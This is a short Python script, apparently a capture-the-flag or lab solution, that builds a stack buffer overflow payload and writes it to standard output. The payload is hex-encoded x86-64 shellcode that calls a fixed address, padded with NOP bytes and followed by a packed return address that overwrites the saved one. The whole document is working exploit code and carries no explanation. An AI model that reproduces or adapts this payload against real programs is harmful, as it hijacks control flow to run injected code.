import struct
import sys

shellcode = bytes.fromhex("bf0400000048b8871a400000000000ffd0")
payload = shellcode + b"\x90"*(24-len(shellcode))
payload += struct.pack("<Q",0x721000800fd0)
payload += b"\n"

sys.stdout.buffer.write(payload)
